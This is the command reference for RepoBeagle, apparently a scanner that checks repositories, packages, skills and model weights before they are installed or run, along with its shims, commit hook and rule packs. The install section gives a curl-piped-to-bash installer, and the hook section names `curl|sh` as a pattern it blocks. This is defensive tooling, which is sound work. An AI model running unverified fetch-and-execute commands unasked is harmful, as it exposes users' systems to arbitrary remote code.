# RepoBeagle command reference

[Quick start](README.md) · [Consumer decisions and integrations](docs/protection.md)

## Install (DGX Spark / any Linux, arm64 or x86_64)
The scanners ship as a prebuilt **public** multi-arch image (no login needed), `ghcr.io/javierbits/repobeagle` (linux/amd64 + linux/arm64). It's built by `.github/workflows/image.yml` on every push to main, on `v*` release tags, weekly, and on manual dispatch. Release tags get `v1.166.0`-style and `stable` tags; main also gets `latest`, `sha-<commit>` and the ISO week (e.g. `2026-W42`). `install.sh` and `repobeagle` default to the image matching the `VERSION` file in the installed source; run `repobeagle --version` to see the installed CLI and image tag.
```bash
curl -fsSL https://github.com/javierbits/repobeagle/raw/HEAD/install.sh | bash
```
The standalone installer downloads the release source into `$BEAGLE_HOME/src` (default `~/.local/share/repobeagle/src`) and writes `~/.local/bin/repobeagle` pointing at it. From a git checkout, run the same options directly:
```bash
git clone https://github.com/javierbits/repobeagle && cd repobeagle
./install.sh                   # docker pull ghcr.io/javierbits/repobeagle:<VERSION tag> + install the repobeagle wrapper
./install.sh --build-local     # fallback: build the same image locally from the Dockerfile
./install.sh --local-tools     # also install gitleaks/semgrep/guarddog/bandit on the host for --no-docker
```
`install.sh` is idempotent. It does the following:
- Checks that Docker is available and pulls (or builds) the image.
- Installs `osv-scanner`, which runs on the host because it needs network. Arch is detected from `uname -m`: aarch64 gets `linux_arm64`, x86_64 gets `linux_amd64`.
- Pins every downloaded artifact to an exact version and verifies its SHA-256 against `checksums.txt`; an artifact without a checksum is refused rather than installed. `image.yml` keyless-signs the image by digest and the installer checks that signature (set `BEAGLE_REQUIRE_SIGNATURE=1` to make an unsigned image fatal; tags published before signing only warn).
- Pins the scanner image too: base image by multi-arch digest, scanner versions in `constraints.txt`. Every report records the exact versions in `meta.tools`, so a diff between two reports is a diff of the code, not of the toolchain. Bumping either is deliberate.
- Writes a thin `~/.local/bin/repobeagle` wrapper.

If Docker isn't available, it installs the host tools automatically, and scans run with `--no-docker`.

How a scan is split up:
```mermaid
flowchart LR
  A["repobeagle scan &lt;url&gt;"] --> B["host temp dir<br/>tempfile.mkdtemp, chmod 0700"]
  B --> C["&lt;work&gt;/src: blobless shallow clone<br/>+ sparse checkout (archives/binaries listed only)<br/>hooks disabled, no repo code executed"]
  C --> D{"Docker image available<br/>and no --no-docker?"}
  D -->|yes| E["docker run --rm --network none --read-only<br/>-v src:/src:ro -v out:/out:rw<br/>--cap-drop ALL, non-root, pids/mem limits"]
  D -->|no| F["local fallback: scanners run on the host<br/>against &lt;work&gt;/src"]
  E --> G["&lt;work&gt;/out/inner.json"]
  F --> G
  B --> H["removed on exit<br/>unless --keep"]
```
- **OSV (host):** lockfiles only.

Set `BEAGLE_IMAGE` to use a different tag (e.g. `ghcr.io/javierbits/repobeagle:latest` for the newest main build).

### Diagnose and update an installation

Run `repobeagle doctor` to see which scanner path is usable, whether the
configured Docker image is available and which host tools are on PATH.
`repobeagle doctor --json` exposes the same checks to scripts. Exit 1 indicates
a missing prerequisite, limited local coverage or a mismatched release image.
A missing optional host tool alone does not fail a Docker installation.
These checks query Docker and PATH without pulling images or scanning a target.
They do not verify signatures, credentials or runtime isolation.

`repobeagle update --check` checks GitHub for a published release. It exits 10
when an upgrade is available, 0 when current and 1 when the answer is unknown.
The last case includes GitHub rate limiting.

For an installation made with `install.sh`, run `repobeagle update`, then
`repobeagle --version`. A checkout install fast-forwards the checkout and installs
its new VERSION; a curl install re-downloads the release source. A stale branch or
missing VERSION cannot advance the wrapper to an incompatible image. If the wrapper
still points to an older release after a previous update, re-run the installer.
Check any explicit `BEAGLE_IMAGE` override first. A successful image refresh can
remove older version tags from the official repository. Custom images, newer tags
and the active image are excluded from cleanup.

For pipx, pip or standalone binaries, update the package or replace the binary
through the original installation method.

### Light mode (pipx / pip, no Docker) — Linux and macOS
The image stays the recommended, hardened path. For hosts that cannot run Docker (CI runners, macOS laptops, airgapped analysis boxes) the scanner is also a normal Python package (stdlib only):

```bash
pipx install .                                              # from a checkout
pipx install git+https://github.com/javierbits/repobeagle   # without a checkout
repobeagle scan tests/fixtures/trap-npm --no-docker
```

Requirements: `python3 >= 3.11` plus whichever host tools the scan shells out to (`gitleaks`, `semgrep`, `guarddog`, `bandit`, `osv-scanner`); install them with `pipx install semgrep guarddog bandit` and `brew install gitleaks osv-scanner`, or skip `--no-docker` and let the image supply them. A missing tool degrades to a note and is listed in the report; it never widens a verdict silently. The wheel ships the custom semgrep rules and the version under `<prefix>/share/repobeagle/` (the scanner falls back to them when no repository `rules/` directory is next to the module), and the console script is `repobeagle`.

macOS: `install.sh` now detects `Darwin` and installs `gitleaks`/`osv-scanner`/`cosign` with Homebrew instead of downloading Linux binaries (it still uses Docker Desktop when available, which runs the same arm64 image). `pipx install .` is the light path on macOS arm64 and needs no container.

- The light path is exercised in CI: the `packaging-macos` job runs `pipx install .` on the macOS arm64 runner image (`macos-latest`), then scans `tests/fixtures/trap-npm --no-docker` with the installed console script from outside the checkout. A packaging contract test checks the wheel entry point, the shipped `VERSION`/semgrep rules fallback and the installer's macOS/Homebrew branch.
- Airgapped hosts: `tools/build_binary.sh` builds a one-file PyInstaller binary (pinned PyInstaller, bundles the module, `VERSION` and the custom semgrep rules) into `dist/repobeagle`; the `binary` workflow publishes linux amd64/arm64 and macOS arm64 artifacts for tags and manual runs. The binary still shells out to the host tools it needs, and the Docker image remains the recommended hardened path.

## Install interceptor (`repobeagle run`)

Use `repobeagle run --consumer --dry-run -- npx -y cowsay@1.6.0` for preflight.
A repository scan alone cannot authorize running a distribution. The package path
checks the resolved set against stored bytes and metadata. Conflicting requirements,
missing artifacts and unbound execution environments hold the request. Dry runs
do not establish a verified runtime. See [protection](docs/protection.md) for
the experimental isolated path. Model download commands use verified acquisition.
An explicit `--repo` and an unrelated arbitrary command in legacy mode can run
on the host. Never treat this compatibility mode as a sandbox.

`npx skills add|use|install <source>` (also `pnpm dlx`, `yarn dlx`, `bunx`,
`bun x`, `npm exec`, bare `skills` and `env`-prefixed forms) is gated on the
skill source, not the `skills` CLI package. The source resolves to a GitHub/git
URL, a local path or a well-known skill index; `run` scans it and refuses
execution with `SKILLS_HANDOFF_REQUIRED` (dry-run reports `would_execute: false`).
Every verdict emits a structured refusal; `--force` cannot override the handoff,
and `--action` values other than `execute` return `ACTION_MISMATCH`. `--repo`
must match the resolved source. Unsupported skills subcommands, `skills install`
without a source, `update`/`upgrade`/`sync`, direct download URLs and skills.sh
packs are refused.

## Default-on gate (`repobeagle on` / `off`)

`repobeagle on` opts into a default-on gate for common fetch, install and run
tools on Linux and macOS (Windows is unsupported). It is never enabled by
`install.sh`; run it explicitly. `repobeagle protect` remains the low-level,
explicit-profile interface for templates and client hooks.

```bash
repobeagle on [--dry-run] [--no-shell] [--no-hooks] [--client CLIENT ...] [--strict] [--json]
repobeagle off [--json]
```

- `on` installs shims for tools present on `PATH` at install time, adds
  marker-delimited shell blocks, and installs hooks for detected agent clients.
  It is idempotent. `--dry-run` reports what would change (including planned
  shell files and detected clients); `--no-shell` skips shell rc edits;
  `--no-hooks` skips client hooks; `--client` limits hooks to the named
  clients; `--strict` records strict mode; `--json` emits a
  `repobeagle-shim-action` document (the coverage document is in
  `status --json`). Exit 0 = done, 1 = partial (some step failed; retryable),
  2 = usage.
- `off` removes the shim directory, our shell marker blocks and rolls back
  hooks that `on` installed (a hook the user installed earlier with `protect`
  is left unchanged). It removes only our block: a drifted block is preserved
  and `off` exits 1, keeping the unresolved items in the manifest so a later
  `off` can retry. Open shells are told to run `hash -r`.
- `status` gains a protection section and a JSON `protection` key (schema
  `repobeagle-protection`, version 1) with active/strict state, each shim's
  real path, whether it is first on `PATH` and what shadows it, shell block
  state, hook client state, uncovered gaps and warnings. Existing keys and
  exit meanings are unchanged; coverage prints even if the inventory database
  fails.

### Shimmed tools and binding

Shims cover `git`, `npm`, `pnpm`, `yarn`, `npx`, `bunx`, `pip`, `pip3`, `pipx`,
`uvx`, `cargo`, `hf`, `huggingface-cli`, `modelscope`, `openface`, `skills` and
`add-skill` when present at `on` time. Non-fetch invocations (for example
`git status`) pass straight through without starting Python. Bare `yarn` (no
subcommand, or only options such as `--frozen-lockfile`) is treated as an install;
`yarn <script>` passes straight through. Every invocation of `npx`, `bunx`, `uvx`,
`pipx`, `skills` and `add-skill` is checked.

| Tool / command | Assessment | Binding claimed |
| --- | --- | --- |
| `git clone` | Resolve source, scan pinned commit | Post-clone `HEAD` must equal the scanned SHA; mismatch exits 2 and says not to use the checkout (it is not deleted). Submodules are not covered. |
| `npx`, `bunx`, `pnpm dlx`, `yarn dlx`, `uvx`, `pipx run`, `cargo install` | Resolve via `get`, scan the package archive with the matching action (`execute` for runners, `install` for cargo) | Root version pinned; transitive dependencies unbound |
| `npm`/`pnpm`/`yarn` install/add/link, `pip install`, `pipx install PKG` | Resolve via `get`, scan the package archive with action `install` | Preflight only (arguments that affect saved manifests are not rewritten); transitive dependencies unbound |
| `hf`, `modelscope`, `openface` downloads/pulls | Resolve HEAD or the given revision, then scan it | Re-resolved after download; movement is reported (exit 0), unavailable exits 3; a full commit revision is immutable and not re-resolved |
| `skills add` | Scan the skill source | Preflight only |

Bare or lockfile installs (`-r`, lockfile-only), unknown options, local paths,
git/URL sources and custom registry configuration (`--registry`, `.npmrc`,
`.yarnrc*`, `bunfig.toml`, `uv.toml`, `.cargo/config*`, `NPM_CONFIG_REGISTRY`,
`BUN_CONFIG_REGISTRY`, `PIP_INDEX_URL`, `UV_INDEX_URL`, `CARGO_REGISTRIES_*`, pip
config files) are labelled "not assessed" and proceed without resolving those names
against public registries. The same applies when a proxy is configured together
with weakened TLS (`strict-ssl=false`, `ca`, `cafile`, or the pnpm/yarn
equivalents such as `strictSsl`, `enableStrictSsl` and `httpsCaFilePath`; settings
may be split across files and environment variables). Transitive dependencies are
never bound.

### Decisions and exit codes

Shim holds use the same decision vocabulary as scans, independent of the
engine's own exit status (a Python traceback also exits 1, so only a parsed
token line can signal a hold):

| Exit | Meaning |
| --- | --- |
| 0 | ALLOW / proceed |
| 1 | REVIEW held (TTY prompt declined or non-TTY run-now hold) |
| 2 | BLOCK held |
| 3 | INSUFFICIENT held (strict mode, or run-now REVIEW_REQUIRED) |
| 4 | ERROR held (strict mode on engine error/timeout) |

Fail-open: an engine error or timeout prints a warning and proceeds, unless
strict mode is active (`--strict` or `BEAGLE_SHIM_STRICT=1`), which holds
INSUFFICIENT as 3 and ERROR as 4. BLOCK always holds with exit 2. A held
command prints `repobeagle: HELD <outcome>`, the reason and the next step.

`BEAGLE_APPROVE=<subject_digest>` releases only REVIEW and
INSUFFICIENT-REVIEW_REQUIRED for that exact artifact (the decision is logged).
It never releases BLOCK or strict holds.

### Environment variables

| Variable | Effect |
| --- | --- |
| `BEAGLE_STATE_HOME` | State root; shim state lives in `<state>/shims/` |
| `BEAGLE_APPROVE` | Approve one REVIEW-level artifact by subject digest (logged) |
| `BEAGLE_SHIM_STRICT` | `1` enables strict mode for shims (same as `--strict`) |
| `CI` | Set: `on` makes no shell rc edits |

### State files

Under `<state>/shims/` (directories `0700`, data files `0600`):

- `bin/` — generated POSIX sh shims
- `env.sh` — PATH setup sourced by the shell blocks
- `manifest.json` — active state, strict flag and installed shims/hooks
- `log.ndjson` — local log of non-ALLOW decisions only (tool, redacted
  subject, digest, outcome, binding, reason codes and token kind or hold code);
  capped at 256 KiB / 200 lines, never sent anywhere
- `pending/` — pending post-execution verification records

The loop guard is the inherited `BEAGLE_SHIM_SEEN="<real>#<cwd-hash>:<argv-hash>;"`
environment variable: the shim exports it before every `exec`, and a wrapper that
re-enters the same tool with the same arguments in the same working directory (same
process or a child) is skipped in favour of the next real binary on `PATH`. A nested
call with different arguments or a different directory is still assessed; after 32
re-entries for one real+cwd pair (a wrapper that rewrites arguments), that binary is
skipped too. Non-trigger commands check the key in the shell before `exec`.

### Shell files edited

`on` edits the current shell (`$SHELL`; bash when unset or unknown). Run it once
under each shell you use. Marker blocks use `# >>> repobeagle shims >>>` and
`# <<< repobeagle shims <<<` and source `env.sh` only if readable:

| Shell | Files |
| --- | --- |
| bash | `~/.bashrc`, plus `~/.bash_profile` if present, else `~/.profile` |
| zsh | `~/.zshrc` and `~/.zprofile` |
| fish | `~/.config/fish/conf.d/repobeagle.fish` |

Symlinked dotfiles are refused and reported. No rc edits are made when `CI` is
set; use `--no-shell` and add the printed shim directory to `PATH` yourself.

### Internal protocol

The shims call the internal `_shim` command; it is not a user interface:

```text
repobeagle _shim check <tool> [--real PATH] [--pid PID] [--tty] [--strict] -- <tool-args...>
repobeagle _shim verify <id>
```

`check` builds the full argv (`[tool, *tool-args]`), classifies it and writes
exactly one token line to stdout; human notices go to stderr. Exit 0 means a
token was emitted:

```text
proceed
pin<TAB><shlex-joined full argv>
verify<TAB><id>
skip<TAB><real path>
hold<TAB><code>
```

`pin` carries the full argv (including the tool name); the shim drops argv[0]
after `eval "set -- $A"` so the real tool never sees its own name as an
argument. `skip` tells the shim to drop that real binary and resolve the next
one on `PATH`. `verify <id>` exits 0 verified, 2 failed (for example a clone
`HEAD` moved) and 3 unavailable; the shim exits 2 only when verify exits 2 and
otherwise keeps the real tool's exit code. A clone that proceeds on REVIEW or
INSUFFICIENT is verified too.

### Uncovered

The gate is a guardrail, not a sandbox. Always uncovered: absolute paths to
real tools, reset or replaced `PATH`, activated virtualenv `pip`,
`python -m pip`, `pip download`/`pip wheel`, later `PATH` prepends (nvm/pyenv
switching), shell functions and aliases, GUI-launched apps, `uv`, `bun`, `docker`,
and direct downloads
(`curl`/`wget`/browser). Static analysis cannot see runtime-only payloads.

### Manual removal

Run `repobeagle off`. If the CLI is unavailable, delete `<state>/shims/` and
remove the `# >>> repobeagle shims >>>` … `# <<< repobeagle shims <<<` block
from the shell files listed above, then run `hash -r` in open shells. Client
hook rollback can be done with `repobeagle protect --rollback --profile DIR`
or by removing the hook entries RepoBeagle installed.

## Commit-time gate (`repobeagle hook`)
`repobeagle hook install` appends a marker-delimited block to the repository's `pre-commit` hook. The block runs `repobeagle hook check`, which materializes the **staged index** with `git checkout-index` into a temp tree and scans that: a staged `curl|sh` blocks, a change that is only in the working tree does not. A pre-existing hook stays in front and still runs.
- Blocks findings at/above `--min-severity` (default **high**), honours `--no-docker`, `--fast` and `--max-seconds` (default 300), and is offline by default (`--no-osv --no-trust`); pass `--with-network` to include those stages. Findings are listed with file:line; the commit is refused unless `git commit --no-verify` is used, which is why this pairs with CI, not replaces it.
- Runs the opt-in `--secrets` stage (gitleaks) on the staged tree: a hardcoded credential in your own commit is a leak to fix, unlike a third-party scan where the author's leaked secret says nothing about whether the code is safe to run.
- `--uninstall` restores the exact pre-install bytes from the backup written at install time (or removes the hook if it did not exist), so a customized hook is not lost. Re-running `install` replaces only the marker block.
- Fail-open by design: if the index cannot be materialized or the scan produces no report, the hook prints one line (`allowing the commit`) rather than silently skipping or blocking on infrastructure.
- The subset is explicit: the hook scans the whole staged tree (not only a diff), executes no repository code itself, and `hook check --tree DIR` is available for manual/test use.

## Rule packs (`.repobeagle/rules/*.yml`)
Teams can ship regex rules without editing the scanner. A pack is a versioned file, loaded automatically from the scanned tree (and fetched on the metadata `head` path), whose rules compile into the same finding shape as the built-in checks:
```yaml
version: 1
rules:
  - id: no-console-log          # reported as the rule id
    paths: ["src/**/*.js"]       # globs, relative to the repo root
    regex: '^\s*console\.log\('  # per-line regex; must be anchored with ^ or \b
    severity: low
    meaning: "console.log left in shipped code"
    remediation: "use the project logger"
    fixtures:                     # required: at least one of each
      positive: ["console.log('x')"]
      negative: ["logger.info('x')"]
```
- `repobeagle rules lint <pack-or-dir>` validates schema/version, unique ids, severity, paths, meaning/remediation, regex compilation, **anchoring** (`^`/`\b`: the scanner matches line by line, never a whole-file search) and **catastrophic backtracking** (nested quantifiers like `(a+)+`). Any error exits 1; nothing is skipped silently.
- `repobeagle rules test <pack-or-dir>` lints first, then places each fixture in a matching path, runs the rule pipeline and requires every positive fixture to fire the exact rule id and every negative not to. CI uses the same command for contributed packs.
- Scan integration: findings carry `tool: "rules"`, the configured severity/meaning and the `remediation`; matches are capped at 20 per rule with a summary finding; `meta.rule_packs` records the files and rule count. An invalid pack aborts the scan (exit 1) and an explicit `.repobeagle.yml` rule override or persona delta applies to pack ids like any other.
- Packs are additive and regex-only: they cannot express context-sensitive logic, and an id that collides with a built-in rule simply shares the suppression/override namespace.

## Built-in ruleset versioning
The built-in rule ids and severities are a compatibility surface: baselines, `trend`, `.repobeagleignore`, policy overrides and downstream consumers match on them. Every report therefore records `meta.ruleset_version` (semver), next to the `meta.ruleset` digest that only proves two reports came from different rule sets.
- The policy is explicit and generated: **major** = a rule id was renamed/removed or a rule's severity changed; **minor** = a rule's meaning was reworded or a rule was added; **patch** = no consumer-visible change. The generator derives the change list from the rule registry; you do not hand-write it.
- Generated files (do not edit): `RULES.md` (id, severity, since, changed), `CHANGELOG-rules.md` (each version and its changes) and `repobeagle/rules/version.py` (the machine-readable manifest/history shipped with the scanner).
- `python3 tools/ruleset.py --check` is the lint and runs in CI. It fails when the registry moved without a new version, when the declared bump is smaller than the change requires, or when the generated files are stale. After an intended rule change run `python3 tools/ruleset.py --write --bump major|minor|patch`; the tool refuses a bump smaller than the diff requires and names a rename as a rename.
- `repobeagle verify` rejects a report whose ruleset **major** differs from the scanner and prints the recorded changes from the changelog (for example the renamed ids); a minor/patch difference is a warning. Reports produced before versioning existed stay valid and say that compatibility is unproven.

## GitHub Actions data flow
The `gha-*` checks still match text, but a parsed pass also resolves the finite values behind workflow expressions:
- `gha-expression-unpinned` (low for first-party, medium when a third-party action is unpinned): a `uses:` built from `${{ matrix.* }}`, `${{ inputs.* }}` or `${{ env.* }}` is expanded to its possible action references; any unpinned value fires, an all-40-character-SHA matrix stays quiet. Expansion is capped (256 combinations); an expression with more values, a function call, or an unknown name is judged **assume worst** and says so in the finding.
- `gha-secret-to-third-party` (medium): a `${{ secrets.* }}` interpolated into the `with:` of an action outside `actions/`, `github/` and local `./` actions. A secret passed to `actions/checkout` stays quiet.
- `gha-secret-in-run` (info): a secret interpolated into a shell `run:` (including `run: |` block scalars), where quoting/xtrace/logging can leak it.
Only single-variable expressions are evaluated; arbitrary expression functions are never run. YAML anchors/tags that the subset parser cannot handle fall back to the literal checks, so a workflow is never skipped silently for a new reason.

## Optional syscall trace (`--trace`)
Everything above is static. `repobeagle scan <target> --trace` additionally **runs only the install phase** inside the same hardened container and verifies capability claims with `strace`:
- Detected install-time code only: npm `preinstall`/`install`/`postinstall` lifecycle scripts and Python install (`pip install --no-deps --no-build-isolation --no-index`, so no network is needed for the Python path). Tests and builds are never run.
- The trace container keeps the same isolation (`--read-only`, non-root, `--cap-drop ALL`, pids/memory limits, `HOME=/tmp`) and uses a disposable writable copy with network disabled; `execve`, `connect` and `openat` are recorded. `BEAGLE_TRACE_TIMEOUT`/`--trace-timeout` bounds it (default 300 s).
- Evidence is folded into the capability map: hosts from the executed command lines, executed programs, and opened secret paths are marked `verified: true, source: trace` (loopback connects are skipped); `meta.trace` records the commands, syscall counts, exit code and network mode, and an `info` finding states how many values were confirmed. Static claims that match the observed values flip; the rest stay `static`.
- What it proves: what the install scripts actually contacted and executed **inside the container**. Host secrets are structurally unreachable (`HOME=/tmp`, nothing mounted), so it does not verify credential reads against your home directory. The default (no `--trace`) still never executes repository code.
- The image ships `strace` and `node` for this; a missing Docker image/`--no-docker` turns `--trace` into a note, not a failed scan.

## Workspaces and monorepos
A monorepo is scanned as one tree, but findings and first-party inference respect package boundaries:
- **Detection**: npm/pnpm/yarn `workspaces`, Cargo `[workspace] members`, `go.work` modules and nested Python projects (`pyproject.toml`/`setup.py`); capped by `BEAGLE_MAX_PACKAGES` (default 50, the report says when the cap was hit). Only declared workspace members are considered, never a guessed directory.
- **Attribution**: findings whose `file` lies inside a package carry `package` (the manifest name) and `package_path`; the human report prints `package: …`. Findings outside any package belong to the `(root)` bucket. Cross-workspace dependencies stay attributed to the package whose lockfile path produced them.
- **First-party inference per package**: `own_domains()` is computed per package root (its own `CNAME`/`package.json`/`pyproject.toml`/…, plus `hosts` from `.repobeagle.yml`), so package A's `CNAME` cannot mark package B's host as first-party, and root domains do not leak into packages. `meta.workspace` lists the packages and per-package severity counts (including `(root)`); their sum equals the report's totals.
- Limits: a workspace member that is not declared by a manifest is treated as part of the enclosing package/root, and one package's lockfile is not expanded into its siblings' attribution beyond its own path.

## Archives and release assets
Archives are a documented blind spot when they sit inside a repo (they are flagged, never extracted). They can be inspected when they *are* the target, or when they are release assets:
```bash
repobeagle scan ./bundle.zip              # zip/tar/tar.gz extracted to the temp dir under limits, then scanned
repobeagle scan OWNER/REPO --release-assets OWNER/REPO   # latest release's archive assets, same treatment
```
- `safe_extract()` rejects absolute paths and `..` members, never creates or follows symlinks (they are recorded as `archive-skipped` findings), and caps entries (`BEAGLE_ARCHIVE_MAX_ENTRIES`, default 5000), per-entry bytes (`BEAGLE_ARCHIVE_MAX_ENTRY_BYTES`, 64 MiB) and total bytes (`BEAGLE_ARCHIVE_MAX_TOTAL_BYTES`, 512 MiB) before and while extracting. Hitting a cap is a `low` `archive-truncated` finding; extraction stops cleanly, so a decompression bomb cannot fill the disk.
- `.zip`, `.tar`/`.tar.gz`/`.tgz`/`.tar.xz`/`.tar.bz2` and single-file `.gz`/`.xz`/`.bz2` are expanded one level; `.7z`/`.rar`/`.zst` stay flagged as uninspectable, and an encrypted zip keeps its existing finding instead of failing.
- `--release-assets OWNER/REPO` downloads up to five archive assets of the latest GitHub release (`BEAGLE_ASSET_MAX_BYTES`, 200 MiB each), extracts them under the same limits and scans the contents; their findings carry a `release-assets/<asset>/` path prefix, and `meta.release_assets` records each asset (bytes, entries, extracted, truncated, findings). Download failures degrade to a note.
- The extracted members are scanned as a normal tree (secrets, workflows, manifests, telemetry); the archive itself is never executed.

## Personas (`--as`)
`--as consumer|agent-operator|ci|maintainer` applies a **severity lens** over rule ids before the verdict: the persona's table moves matching findings (globs like `gha-*`) up or down the `info→critical` scale, then the profile thresholds decide the verdict. `repobeagle --list-personas` prints each lens, what it cares about and its deltas. It works on `scan`, `head`, `gate` and `batch` (`meta.persona` records it and the human report prints `persona: …`).

The four lenses: **consumer** (running it on my machine: install payloads and secrets up, CI/dev rules down, telemetry up), **agent-operator** (hidden markdown instructions, invisible text, MCP/tool permissions up), **ci** (workflow shell, install hooks, unpinned bases, dependency confusion up) and **maintainer** (telemetry/privacy noise down, structural findings unchanged). Example: `trap-gha` is YELLOW by default and RED with `--as ci`; `trap-skill` is RED for `--as agent-operator`; `trap-telemetry` stays YELLOW under `--as maintainer`.

Persona and profile are deliberately different dimensions — a persona changes rule severities, the profile changes the verdict thresholds; an explicit `.repobeagle.yml` rule override wins over a persona delta (config is applied last), and an unknown persona/rule id is an error. Combining `--as` with a profile is supported and documented; there is no silent "strongest wins".

## Per-repository policy (`.repobeagle.yml`)
A repository can declare its policy next to its code. `scan` and the metadata `head` path read `.repobeagle.yml` from the scanned tree, validate it before doing work, and record what was applied in `meta.config`:
```yaml
profile: strict          # used when no --strict/--balanced/--relaxed flag is given (an explicit CLI profile wins)
rules:                   # per-rule severity override, exact id or glob; unknown ids are errors
  telemetry-devtool: info
hosts:                   # treated as first-party: no third-party-* findings, endpoints count as own
  - cdn.example.com
custom_checks:           # regex checks that emit file:line findings with the configured severity
  - id: no-print
    paths: ["src/**/*.py"]
    pattern: '\bprint\('
    severity: low
    meaning: "debug print in library code"
```
- JSON is accepted too (it is valid YAML); the built-in parser covers block mappings/lists, inline `[...]` lists, quoted scalars and comments — not anchors or multi-line strings. Errors name the file element (and nearby rule ids for typos).
- Unknown rule ids, severities or profiles, uncompilable regexes and empty paths/meanings fail the scan (exit 1) instead of being silently ignored.
- Overridden findings keep their rule id/title and are re-graded before the verdict; the overrides are listed in `meta.config.rules`. Custom checks are capped at 20 matches per check with a summary finding, and their findings use the `custom-check` rule with the configured severity and meaning.
- The config content is part of the content-addressed analysis cache key, so editing the policy invalidates cached results. Defaults are identical when the file is absent.

## Use it as an agent skill

`skill/SKILL.md` is a first-party skill that teaches an agent **when** to reach for RepoBeagle (before cloning/installing/running something untrusted, before enabling an MCP server or skill, on dependency PRs, before trusting a badge), **which mode** to use (`head`, `scan`, `run`, `gate`/`batch`, `verify`, `explain`/`diff`, `init`/`feedback`) and **how to read the verdict** — verdict/exit codes, `meta.complete`/`meta.scope`/`meta.tools`, finding fields (including `fixed_in`, `dependency_path`, `package`), suppression state, and the stop rules. `skill/mcp.json` registers the stdio MCP server (`repobeagle mcp`).

```bash
# pin the same release tag as your agent skill and the scanner
cp skill/SKILL.md <your-agent-skills-dir>/repobeagle/SKILL.md     # or point your loader at the checkout
cp skill/mcp.json <your-agent-skills-dir>/repobeagle/mcp.json     # MCP host: registers `repobeagle mcp`
# light-mode installs ship the same files at <prefix>/share/repobeagle/skill/
```

The skill is a drift-guarded document: `tests/test_skill.py` extracts every documented `repobeagle …` invocation, asserts its subcommand and flags exist in `--help`, executes every recipe against the fixtures (the `{json}` placeholder is a temp path), and checks every documented JSON field against a real report or the module source. The recipes cover `--version`, `head`, `scan --strict`, `explain --target`, `gate` and `run --repo`; the prose covers the network/partial/trace caveats. When the CLI changes, CI fails until the skill is updated.

## Usage
```bash
repobeagle scan <git-url | local-dir> [--ref <branch|tag|sha>] [--since <rev>] [--skill-selector NAME_OR_PATH] [--strict|--balanced|--relaxed] [--keep] [--json out.json]
                [--no-docker] [--no-osv] [--offline-vulnerabilities] [--verify-deps] [--all] [--min-severity info|low|medium|high|critical] [--no-color]
                [--no-cache] [--fresh] [--no-index] [--as consumer|agent-operator|ci|maintainer] [--release-assets OWNER/REPO] [--trace] [--fast] [--ai-demote | --judge]
                [--require-evidence static|manifest|dependency|api|trace]
                [--attest [--attest-repo OWNER/REPO]] [--group-by owner] [--only-owner OWNER]
                [--baseline old.json [--baseline-min-severity medium]] [--privacy-only | --no-privacy] [--no-redact]
                [--html out.html] [--sbom sbom.json] [--max-seconds SECONDS] [--jobs N]
repobeagle privacy <git-url | local-dir> [same scan options]
repobeagle explain <report.json | RULE> [--accept RULE...] [--target green|yellow] [--write [--ignore-file FILE] [--reason TEXT]] [--json out.json]
repobeagle supply-chain <report.json> [--json out.json]
repobeagle qualify <report.json> [--json out.json]
repobeagle judge-bench [--json out.json] [--live] [--url URL] [--repeats N]
repobeagle navigate [--list] [--once] [--json out.json]
repobeagle inventory [--db FILE] list|show ID|history [--limit N] [--artifact ID] [--since YYYY-MM-DD]|dependencies|observations|approve|import|forget|prune
repobeagle recheck --all|--since YYYY-MM-DD|--id ID [--offline] [--dry-run] [--rehash-observations] [--inventory-db FILE] [--json out.json]
repobeagle local-watch [--once] [--interval S] [--jitter S] [--retries N] [--retry-delay S] [--max-cycles N] [--offline] [--dry-run] [--rehash-observations] [--state-file FILE] [--notification-config FILE] [--destination URL] [--print-scheduler cron|systemd|launchd] [--json out.json]
repobeagle diff <old.json> <new.json> [--min-severity medium] [--json out.json]
repobeagle diff <git-url>@<refA> <git-url>@<refB> [--min-severity high] [--no-docker] [--no-osv] [--no-trust] [--timeout S] [--json out]
repobeagle trend <github-repo | report-dir | report.json...> [--branch BRANCH] [--limit N] [--json out.json]
repobeagle serve [--host HOST] [--port PORT] [--cache DIR] [--root DIR] [--ip-budget N] [--repo-budget N] [--concurrency N] [--sign [--key FILE]] [--public-url URL] [--watch-allow-private] [--watch-timeout S] [scan flags]
repobeagle app [--host HOST] [--port PORT] [--secret TEXT] [--app-id ID] [--private-key FILE] [--token TOKEN] [--api-url URL] [--root DIR] [scan flags]
repobeagle index [ENTRY...] [--repos FILE] [--out DIR] [--jobs N] [--cap N] [--sign [--key FILE]] [scan flags] [--json out.json]
repobeagle release <owner/repo> [--tag TAG] [--package NAME] [--ecosystem npm|pypi|crates] [--version VERSION] [--repo DIR] [--tarball FILE] [--registry-json FILE] [--json out.json]
repobeagle fix <local-dir> [--dry-run] [--pins FILE] [--no-network] [--patch FILE] [--json out.json]
repobeagle head <owner/repo | github-url | local-dir> [--strict|--relaxed] [--json out.json] [--markdown] [--no-cache] [--as PERSONA]
repobeagle gate <entries-file> [--baseline old.json] [--json out.json] [--markdown] [--jobs N] [--report-only] [--strict|--relaxed] [--as PERSONA]
repobeagle batch <targets-file> [--jobs N] [--json DIR] [--strict|--relaxed] [--as PERSONA] [scan offline flags]
repobeagle org <owner> [--local-root DIR] [--out DIR] [--json FILE] [--csv FILE] [--since ORG_JSON] [--max-repos N] [--jobs N] [scan flags]
repobeagle audit --installed [--root DIR] [--ecosystem npm|pip|cargo] [--pip-json FILE] [--cargo-json FILE] [--npm-root DIR] [--stale] [--no-osv] [--no-scan] [--max-packages N] [--max-repos N] [--json FILE]
repobeagle audit --skills [--root DIR] [--skills-root DIR ...] [--max-skills N] [--max-skill-bytes N] [--max-skill-files N] [--state FILE] [--no-state] [--no-home] [--no-docker] [--fast] [--jobs N] [--max-seconds S] [--json FILE] [--no-color]
repobeagle audit-skills [same skills flags]
repobeagle audit --weights [--weights-root DIR ...] [--no-default-roots] [--verify-source] [--max-weight-files N] [--max-weight-bytes N] [--db FILE] [--no-state] [--json FILE] [--no-color]
repobeagle audit --all-local [same audit flags]
repobeagle audit --installed --track [same installed flags]
repobeagle verify-weight PATH [--loader safetensors|gguf|onnx|keras|savedmodel] [--expect-repo OWNER/NAME] [--expect-commit SHA] [--expect-digest DIGEST] [--feed FILE --feed-key FILE] [--feed-min-sequence N] [--receipt FILE --trust FILE [--bundle FILE]] [--pin] [--allow-pinned] [--allow-stat-cache] [--no-remote-code] [--db FILE] [--json] [--no-color]
